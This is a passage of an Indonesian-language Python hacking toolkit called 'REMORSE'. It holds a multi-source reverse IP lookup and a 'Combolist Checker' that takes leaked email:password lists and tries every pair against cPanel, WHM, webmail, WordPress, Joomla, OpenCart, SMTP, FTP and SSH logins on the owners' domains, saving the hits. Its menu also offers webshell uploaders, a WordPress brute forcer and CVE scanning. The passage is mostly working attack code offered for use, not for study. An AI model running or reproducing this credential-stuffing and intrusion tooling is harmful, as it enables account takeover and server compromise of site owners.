                soup = BeautifulSoup(response.text, 'html.parser')
                domains = []
                
                # Try multiple methods to extract domains
                # Method 1: Table extraction
                table = soup.find('table', {'class': 'table'})
                if table:
                    rows = table.find_all('tr')[1:]  # Skip header
                    for row in rows:
                        cols = row.find_all('td')
                        if cols:
                            domain_text = cols[0].text.strip()
                            if domain_text and '.' in domain_text:
                                domain = self.extract_domain(domain_text)
                                if domain and domain not in domains:
                                    domains.append(domain)
                
                # Method 2: Regex extraction
                if not domains:
                    domain_patterns = [
                        r'([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})',
                        r'https?://([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})'
                    ]
                    for pattern in domain_patterns:
                        found = re.findall(pattern, response.text)
                        for domain in found:
                            domain = self.extract_domain(domain)
                            if domain and domain not in domains:
                                domains.append(domain)
                
                return domains
        except Exception as e:
            print(f"  [RapidDNS Error] {ip}: {e}")
        return []
    
    def webscan_reverse(self, ip):
        """Reverse IP using WebScan API"""
        try:
            time.sleep(random.uniform(0.1, 0.5))
            url = f"https://api.webscan.cc/?action=query&ip={ip}"
            headers = {'User-Agent': self.get_user_agent()}
            response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    domains = []
                    for item in data:
                        if 'domain' in item:
                            domain = self.extract_domain(item['domain'])
                            if domain and domain not in domains:
                                domains.append(domain)
                    return domains
                except:
                    return []
        except Exception as e:
            pass
        return []
    
    def hackertarget_reverse(self, ip):
        """Reverse IP using HackerTarget API"""
        try:
            time.sleep(random.uniform(0.3, 0.8))
            url = f"https://api.hackertarget.com/reverseiplookup/?q={ip}"
            headers = {'User-Agent': self.get_user_agent()}
            response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200 and 'error' not in response.text.lower():
                domains = []
                for line in response.text.strip().split('\n'):
                    if line and '.' in line:
                        domain = self.extract_domain(line)
                        if domain and domain not in domains:
                            domains.append(domain)
                return domains
        except Exception as e:
            pass
        return []
    
    def yougetsignal_reverse(self, ip):
        """Reverse IP using YouGetSignal"""
        try:
            time.sleep(random.uniform(0.5, 1.5))
            url = "https://domains.yougetsignal.com/domains.php"
            payload = {
                'remoteAddress': ip,
                'key': '',
                '_': str(int(time.time() * 1000))
            }
            headers = {
                'User-Agent': self.get_user_agent(),
                'X-Requested-With': 'XMLHttpRequest',
                'Referer': 'https://www.yougetsignal.com/tools/web-sites-on-web-server/'
            }
            response = requests.post(url, data=payload, headers=headers, timeout=10)
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    if data.get('status') == 'Success':
                        domains = []
                        for item in data.get('domainArray', []):
                            if len(item) > 0:
                                domain = self.extract_domain(item[0])
                                if domain and domain not in domains:
                                    domains.append(domain)
                        return domains
                except:
                    return []
        except Exception as e:
            pass
        return []
    
    def viewdns_reverse(self, ip):
        """Reverse IP using ViewDNS"""
        try:
            time.sleep(random.uniform(0.2, 0.7))
            url = f"https://viewdns.info/reverseip/?t=1&host={ip}"
            headers = {
                'User-Agent': self.get_user_agent(),
                'Referer': 'https://viewdns.info/'
            }
            response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'html.parser')
                domains = []
                
                # Look for table with domains
                tables = soup.find_all('table')
                for table in tables:
                    rows = table.find_all('tr')
                    for row in rows[1:]:  # Skip header
                        cols = row.find_all('td')
                        if len(cols) >= 1:
                            domain_text = cols[0].text.strip()
                            if domain_text and '.' in domain_text:
                                domain = self.extract_domain(domain_text)
                                if domain and domain not in domains:
                                    domains.append(domain)
                return domains
        except Exception as e:
            pass
        return []
    
    def process_ip(self, ip, methods, counter):
        """Process a single IP with all methods"""
        all_domains = []
        
        # Validate IP format
        try:
            socket.inet_aton(ip)
        except socket.error:
            print(colored(f"[{counter}] Invalid IP: {ip}", 'red'))
            return []
        
        print(colored(f"[{counter}] Processing IP: {ip}", 'cyan'))
        
        # Try each reverse IP method
        for method_name, method_func in methods:
            try:
                domains = method_func(ip)
                if domains:
                    print(colored(f"     [{method_name}] Found {len(domains)} domains", 'green'))
                    all_domains.extend(domains)
                else:
                    print(colored(f"     [{method_name}] No domains found", 'yellow'))
            except Exception as e:
                print(colored(f"     [{method_name}] Error: {str(e)[:50]}", 'red'))
        
        # Remove duplicates
        unique_domains = list(set(all_domains))
        
        if unique_domains:
            print(colored(f"     [Total] {len(unique_domains)} unique domains found", 'green'))
        else:
            print(colored(f"     [Total] No domains found", 'red'))
        
        return unique_domains
    
    def reverse_ip_from_file(self, input_file, output_file='reversed_domains.txt', threads=10, use_all_methods=False):
        """Reverse IP from a file containing IP addresses"""
        try:
            # Read IPs from file
            with open(input_file, 'r') as f:
                ips = [line.strip() for line in f if line.strip()]
            
            if not ips:
                print(colored("[!] No IP addresses found in file", 'red'))
                return
            
            print(colored(f"\n[+] Starting Reverse IP Lookup", 'green'))
            print(colored(f"[+] Input File: {input_file}", 'cyan'))
            print(colored(f"[+] Output File: {output_file}", 'cyan'))
            print(colored(f"[+] IPs to process: {len(ips)}", 'cyan'))
            print(colored(f"[+] Threads: {threads}", 'cyan'))
            print(colored(f"[+] Methods: {'All' if use_all_methods else 'Basic'}", 'cyan'))
            print(colored("-" * 60, 'yellow'))
            
            # Clear output file
            open(output_file, 'w').close()
            self.results = []
            
            # Define methods to use
            basic_methods = [
                ('RapidDNS', self.rapiddns_reverse),
                ('WebScan', self.webscan_reverse),
                ('HackerTarget', self.hackertarget_reverse)
            ]
            
            all_methods = basic_methods + [
                ('YouGetSignal', self.yougetsignal_reverse),
                ('ViewDNS', self.viewdns_reverse)
            ]
            
            methods = all_methods if use_all_methods else basic_methods
            
            # Process IPs with thread pool
            with ThreadPoolExecutor(max_workers=threads) as executor:
                futures = {}
                counter = 1
                
                for ip in ips:
                    future = executor.submit(self.process_ip, ip, methods, counter)
                    futures[future] = (ip, counter)
                    counter += 1
                
                # Collect results
                for future in as_completed(futures):
                    ip, idx = futures[future]
                    try:
                        domains = future.result()
                        for domain in domains:
                            self.save_domain(domain, output_file)
                    except Exception as e:
                        print(colored(f"[{idx}] Error processing {ip}: {e}", 'red'))
            
            # Print summary
            print(colored("\n" + "=" * 60, 'green'))
            print(colored(f"[+] Reverse IP Completed!", 'green'))
            print(colored(f"[+] Total unique domains found: {len(self.results)}", 'cyan'))
            print(colored(f"[+] Results saved to: {output_file}", 'cyan'))
            
            # Show sample results
            if self.results:
                print(colored("\n[+] Sample results:", 'yellow'))
                for i, domain in enumerate(self.results[:5]):
                    print(colored(f"     {i+1}. {domain}", 'white'))
                if len(self.results) > 5:
                    print(colored(f"     ... and {len(self.results) - 5} more", 'white'))
            
        except FileNotFoundError:
            print(colored(f"[!] File not found: {input_file}", 'red'))
        except Exception as e:
            print(colored(f"[!] Error: {e}", 'red'))

def reverse_ip_menu():
    """Menu nomor 9 — Reverse IP Lookup"""
    try:
        print(colored("\n[ Reverse IP Lookup ]", 'cyan'))
        print(colored("=" * 50, 'yellow'))
        
        reverse_ip = ReverseIP()
        
        # Get input file
        input_file = input(colored("Enter IP list file (e.g., ips.txt): ", 'white')).strip()
        
        if not os.path.isfile(input_file):
            print(colored(f"[!] File not found: {input_file}", 'red'))
            pause()
            return
        
        # Get thread count
        try:
            threads = int(input(colored("Threads (recommended 10-50): ", 'white')).strip() or "20")
        except ValueError:
            threads = 20
        
        # Ask for method selection
        print(colored("\n[ Select Method ]", 'cyan'))
        print(colored("1. Basic methods (faster, less thorough)", 'white'))
        print(colored("2. All methods (slower, more thorough)", 'white'))
        method_choice = input(colored("Choose (1/2): ", 'white')).strip()
        
        use_all_methods = (method_choice == "2")
        
        # Get output file
        output_file = input(colored(f"Output file [default: reversed_domains.txt]: ", 'white')).strip()
        if not output_file:
            output_file = "reversed_domains.txt"
        
        print(colored("\n[+] Starting Reverse IP Lookup...", 'green'))
        print(colored("[+] Press Ctrl+C to stop", 'yellow'))
        
        reverse_ip.reverse_ip_from_file(
            input_file=input_file,
            output_file=output_file,
            threads=threads,
            use_all_methods=use_all_methods
        )
        
    except KeyboardInterrupt:
        print(colored("\n[!] Process interrupted by user", 'yellow'))
    except Exception as e:
        print(colored(f"[!] Error: {e}", 'red'))
    finally:
        pause()
        main_menu()

# --------------- Fitur Combolist Checker (Menu 10) - SAMA PERSIS  ---------------
import concurrent.futures
import re
from ftplib import FTP
import smtplib
import asyncio
import asyncssh
from colorama import Fore, init

# Initialize colorama
init(autoreset=True)

class CkerStyleChecker:
    def __init__(self):
        # Color definitions SAMA PERSIS 
        self.colors = {
            'red': Fore.RED,
            'cyan': Fore.CYAN,
            'white': Fore.WHITE,
            'green': Fore.GREEN,
            'magenta': Fore.MAGENTA,
            'yellow': Fore.YELLOW,
            'blue': Fore.BLUE,
            'reset': Fore.RESET
        }
        
        # Disable warnings SAMA PERSIS 
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        
        # Initialize results dictionary SAMA PERSIS 
        self.results = {}
        
        # Create 'Result' directory SAMA PERSIS 
        os.makedirs('Result', exist_ok=True)
    
    def update_result(self, domain, service, success):
        """SAMA PERSIS """
        if domain not in self.results:
            self.results[domain] = {}
        self.results[domain][service] = success
        self.print_domain_results(domain)
    
    def print_domain_results(self, domain):
        """SAMA PERSIS """
        if domain in self.results:
            result_str = f"{self.colors['white']}http://{domain} "
            services = sorted(self.results[domain].items())
            for service, success in services:
                color = self.colors['green'] if success else self.colors['red']
                result_str += f"{color}[{service}]{self.colors['reset']} "
            print(f"\r{result_str}")
    
    def URLdomain_luv(self, site):
        """SAMA PERSIS """
        site = site.replace("http://", "").replace("https://", "").replace("www.", "")
        return site.split('/')[0].strip()
    
    def get_random_user_agent(self):
        """SAMA PERSIS  (tanpa file)"""
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        ]
        return random.choice(user_agents)
    
    def perform_login(self, url, payload, success_keywords, result_file, user, pwd):
        """SAMA PERSIS """
        try:
            headers = {"User-Agent": self.get_random_user_agent()}
            response = requests.post(url, data=payload, headers=headers, verify=False, timeout=15)
            success = any(keyword in response.text for keyword in success_keywords)
            domain = self.URLdomain_luv(url)
            service_type = result_file.split('/')[-1].split('.')[0].lower()
            
            if success:
                # SAMA PERSIS  format: url@user#pwd
                with open(result_file, 'a') as file:
                    file.write(f"{url}@{user}#{pwd}\n")
            
            self.update_result(domain, service_type, success)
        except Exception:
            domain = self.URLdomain_luv(url)
            service_type = result_file.split('/')[-1].split('.')[0].lower()
            self.update_result(domain, service_type, False)
    
    def check_smtp(self, email, pwd, domain):
        """SAMA PERSIS """
        try:
            smtp_server = f"mail.{domain}"
            port = 587
            with smtplib.SMTP(smtp_server, port, timeout=10) as server:
                server.starttls()
                server.login(email, pwd)
                with open('Result/SMTP.txt', 'a') as file:
                    # SAMA PERSIS  format: email|pwd
                    file.write(f"{email}|{pwd}\n")
                self.update_result(domain, 'smtp', True)
        except Exception:
            self.update_result(domain, 'smtp', False)
    
    def check_ftp(self, email, pwd, domain):
        """SAMA PERSIS """
        try:
            ftp_server = domain
            ftp = FTP(ftp_server, timeout=10)
            ftp.login(user=email.split('@')[0], passwd=pwd)
            with open('Result/FTP.txt', 'a') as file:
                # SAMA PERSIS  format
                file.write(f"[+] URLs: {domain}\n[+] Username: {email}\n[+] Password: {pwd}\n\n")
            self.update_result(domain, 'ftp', True)
            ftp.quit()
        except Exception:
            self.update_result(domain, 'ftp', False)
    
    async def async_check_ssh(self, email, pwd, domain):
        """SAMA PERSIS """
        try:
            username = email.split('@')[0]
            
            options = {
                'username': username,
                'password': pwd,
                'known_hosts': None,
                'preferred_auth': ['password'],
                'connect_timeout': 3,
                'login_timeout': 3
            }
            
            async with await asyncssh.connect(domain, port=22, **options) as conn:
                with open('Result/SSH.txt', 'a') as file:
                    # SAMA PERSIS  format: domain@email#pwd
                    file.write(f"{domain}@{email}#{pwd}\n")
                self.update_result(domain, 'ssh', True)
                
        except (asyncssh.DisconnectError, asyncssh.ProcessError, 
                asyncssh.ChannelOpenError, asyncssh.PermissionDenied,
                OSError, TimeoutError):
            self.update_result(domain, 'ssh', False)
        except Exception:
            self.update_result(domain, 'ssh', False)
    
    def check_ssh(self, email, pwd, domain):
        """SAMA PERSIS """
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(self.async_check_ssh(email, pwd, domain))
        finally:
            loop.close()
    
    def check_cpanel(self, email, pwd):
        """SAMA PERSIS """
        domain = self.URLdomain_luv(email.split('@')[1])
        user = email.split('@')[0]
        payload = {'user': user, 'pass': pwd, 'login_submit': 'Log in'}
        self.perform_login(f'https://{domain}:2083/login/', payload, ['lblDomainName'], 'Result/cPanels.txt', user, pwd)
    
    def check_wehaem(self, email, pwd):
        """SAMA PERSIS  (ada typo 'wehaem' juga sama)"""
        domain = self.URLdomain_luv(email.split('@')[1])
        user = email.split('@')[0]
        payload = {'user': user, 'pass': pwd}
        self.perform_login(f'https://{domain}:2087/login/', payload, ['Top Tools'], 'Result/WHM.txt', user, pwd)
    
    def check_webmail(self, email, pwd):
        """SAMA PERSIS """
        domain = self.URLdomain_luv(email.split('@')[1])
        user = email.split('@')[0]
        payload = {'user': user, 'pass': pwd}
        self.perform_login(f'https://{domain}:2096/login/', payload, ['id_autoresponders'], 'Result/Webmail.txt', user, pwd)
    
    def check_wp_credentials(self, email, pwd, domain):
        """SAMA PERSIS """
        url = f"https://{domain}/wp-login.php"
        username = email.split('@')[0]
        payload = {"log": username, "pwd": pwd}
        self.perform_login(url, payload, ["wpwrap"], "Result/Wordpress.txt", username, pwd)
    
    def check_joomla_credentials(self, email, pwd, domain):
        """SAMA PERSIS """
        url = f"https://{domain}/administrator/index.php"
        username = email.split('@')[0]
        payload = {"username": username, "passwd": pwd, "task": "login"}
        self.perform_login(url, payload, ["control panel"], "Result/Joomla.txt", username, pwd)
    
    def check_opencart_credentials(self, email, pwd, domain):
        """SAMA PERSIS """
        url = f"https://{domain}/admin/index.php"
        username = email.split('@')[0]
        payload = {"username": username, "password": pwd}
        self.perform_login(url, payload, ["common/logout"], "Result/OpenCart.txt", username, pwd)
    
    def check_other_services(self, email, pwd, domain):
        """SAMA PERSIS """
        services = [
            (self.check_cpanel, [email, pwd]),
            (self.check_wehaem, [email, pwd]),
            (self.check_webmail, [email, pwd]),
            (self.check_wp_credentials, [email, pwd, domain]),
            (self.check_joomla_credentials, [email, pwd, domain]),
            (self.check_opencart_credentials, [email, pwd, domain]),
            (self.check_smtp, [email, pwd, domain]),
            (self.check_ftp, [email, pwd, domain]),
            (self.check_ssh, [email, pwd, domain])
        ]
        
        for service_func, args in services:
            try:
                service_func(*args)
            except Exception:
                continue
    
    def read_combolist(self, file_name):
        """SAMA PERSIS """
        combolist = []
        try:
            with open(file_name, "r", encoding='utf-8', errors='ignore') as f:
                for line in f:
                    line = line.strip()
                    if ":" in line:
                        email, password = line.split(":", 1)
                        domain = re.search("@(.*)", email)
                        if domain:
                            domain = domain.group(1)
                            if domain not in ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com", "yahoo.co.id"]:
                                combolist.append((email, password, domain))
                        else:
                            print(f"{self.colors['red']}Error: Email '{email}' does not have a valid domain.")
                    else:
                        print(f"{self.colors['red']}Error: Line '{line}' does not have the correct format.")
        except Exception as e:
            print(f"{self.colors['red']}Error: {e}")
        return combolist
    
    def run_checks(self, email, password, domain):
        """SAMA PERSIS """
        self.check_other_services(email, password, domain)
    
    def brute_force(self, combolist, thread_count):
        """SAMA PERSIS """
        with concurrent.futures.ThreadPoolExecutor(max_workers=thread_count) as executor:
            futures = [executor.submit(self.run_checks, email, password, domain) 
                      for email, password, domain in combolist]
            for future in concurrent.futures.as_completed(futures):
                try:
                    future.result()
                except Exception as e:
                    print(f"{self.colors['red']}[!] Error: {e}")
    
    def run_cker(self, target_file, thread_count=100):
        """SAMA PERSIS  tapi tanpa banner"""
        if not os.path.isfile(target_file):
            print(f"{self.colors['red']}[!] File '{target_file}' does not exist!")
            return
        
        print(f"{self.colors['white']}[{self.colors['green']}+{self.colors['white']}] Combolist Checker for CPANEL - WEBMAIL - SSH - WP PANEL - WHM - SMTP - FTP - JOOMLA - OPENCART\n")
        
        combolist = self.read_combolist(target_file)
        
        if not combolist:
            print(f"{self.colors['red']}[!] No valid combos found!")
            return
        
        print(f"{self.colors['white']}[{self.colors['green']}+{self.colors['white']}] Loaded {len(combolist)} combos")
        print(f"{self.colors['white']}[{self.colors['yellow']}!{self.colors['white']}] Starting checker...\n")
        
        self.brute_force(combolist, thread_count)
        
        # Print summary
        print(f"\n{self.colors['green']}[+] Checking completed!")
        print(f"{self.colors['cyan']}[+] Results saved in 'Result/' directory")

def combolist_checker_menu():
    """Menu nomor 10 — Combolist Checker SAMA PERSIS """
    try:
        print(colored("\n[ Combolist Checker ]", 'cyan'))
        print(colored("=" * 50, 'yellow'))
        print(colored("Check: cPanel, WHM, Webmail, WordPress, Joomla, OpenCart, SMTP, FTP, SSH", 'white'))
        
        # Get combolist file
        combolist_file = input(colored("\nEnter combolist file (format example: url#user@pass): ", 'white')).strip()
        
        if not os.path.isfile(combolist_file):
            print(colored(f"[!] File not found: {combolist_file}", 'red'))
            pause()
            return
        
        # Get thread count
        try:
            thread_count = int(input(colored("Threads [default: 100]: ", 'white')).strip() or "100")
        except ValueError:
            thread_count = 100
        
      
        checker = CkerStyleChecker()
        checker.run_cker(combolist_file, thread_count)
        
    except KeyboardInterrupt:
        print(colored("\n[!] Process interrupted by user", 'yellow'))
    except Exception as e:
        print(colored(f"[!] Error: {e}", 'red'))
    finally:
        pause()
        main_menu()

# ---------------- Banner ----------------
BANNER = r"""
 ██▀███  ▓█████  ███▄ ▄███▓ ▒█████   ██▀███    ██████ ▓█████ 
▓██ ▒ ██▒▓█   ▀ ▓██▒▀█▀ ██▒▒██▒  ██▒▓██ ▒ ██▒▒██    ▒ ▓█   ▀ 
▓██ ░▄█ ▒▒███   ▓██    ▓██░▒██░  ██▒▓██ ░▄█ ▒░ ▓██▄   ▒███   
▒██▀▀█▄  ▒▓█  ▄ ▒██    ▒██ ▒██   ██░▒██▀▀█▄    ▒   ██▒▒▓█  ▄ 
░██▓ ▒██▒░▒████▒▒██▒   ░██▒░ ████▓▒░░██▓ ▒██▒▒██████▒▒░▒████▒
░ ▒▓ ░▒▓░░░ ▒░ ░░ ▒░   ░  ░░ ▒░▒░▒░ ░ ▒▓ ░▒▓░▒ ▒▓▒ ▒ ░░░ ▒░ ░
  ░▒ ░ ▒░ ░ ░  ░░  ░      ░  ░ ▒ ▒░   ░▒ ░ ▒░░ ░▒  ░ ░ ░ ░  ░
  ░░   ░    ░   ░      ░   ░ ░ ░ ▒    ░░   ░ ░  ░  ░     ░   
   ░        ░  ░       ░       ░ ░     ░           ░     ░  ░                                                             
"""

# ---------------- Menu Utama ----------------

def main_menu():
    clear_screen()
    print(BANNER)
    print("""
┌──────────────────────────────────[ REMORSE MENU ]──────────────────────────────────┐
│                                                                                    │
│  [1] Exploit Shells / Uploaders / Filemanager (17k+ Shell List)                    │
│  [2] WordPress Brute Forcer (14 Macro)                                             │
│  [3] All CMS & CVE Scanner                                                         │
│  [4] Domain To Ip                                                                  │
│  [5] Range Ip                                                                      │
│  [6] Webshell Alive Or Dead Checker                                                │
│  [7] Ip Alive Or Dead Checker                                                      │
│  [8] Multi Domain Grabber (haxor.id, zone-xsec.com, defacer.id, defacermirror.com) │
│  [9] Reverse IP Lookup (Find domains sharing same IP)                              │
│  [10] ComboList Checker                                s                            │
│                                                                                    │
└────────────────────────────────────────────────────────────────────────────────────┘
""")
    choice = input("Pilih nomor menu: ").strip()

    if choice == "1":
        pr()
    elif choice == "2":
        wp_bruteforce()
    elif choice == "3":
        cms_cve_scanner()
    elif choice == "4":
        domain_to_ip()
    elif choice == "5":
        range_ips()
    elif choice == "6":
        webshell_detector()
    elif choice == "7":
        ip_live_checker()
    elif choice == "8":
        domain_grabber()
    elif choice == "9":
        reverse_ip_menu()  # New menu item
    elif choice == "10":
        combolist_checker_menu()  # New menu item
    elif choice == "0":
        print("Keluar. Sampai jumpa!")
        sys.exit(0)
    else:
        print("Pilihan tidak valid.")
        pause()
    main_menu()

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print("\nDibatalkan pengguna. Keluar...")
        sys.exit(0)